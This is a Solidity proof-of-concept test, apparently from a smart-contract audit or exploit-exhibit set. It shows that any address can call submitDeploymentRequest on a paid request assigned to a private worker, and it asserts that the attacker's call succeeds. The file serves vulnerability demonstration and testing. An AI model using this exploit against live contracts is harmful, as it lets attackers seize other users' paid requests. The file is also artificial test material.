// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address honestWorker = address(0xC0FFEE);
        address attacker = address(0xA11CE);

        mockToken.mint(user, 1000 ether);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);

        bytes32 pid = keccak256("private-worker-project");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithToken(pid, proposal, honestWorker, url, address(mockToken));

        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, requestID);
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);

        assertTrue(ok, "attacker could not claim private-worker request");
    }
}
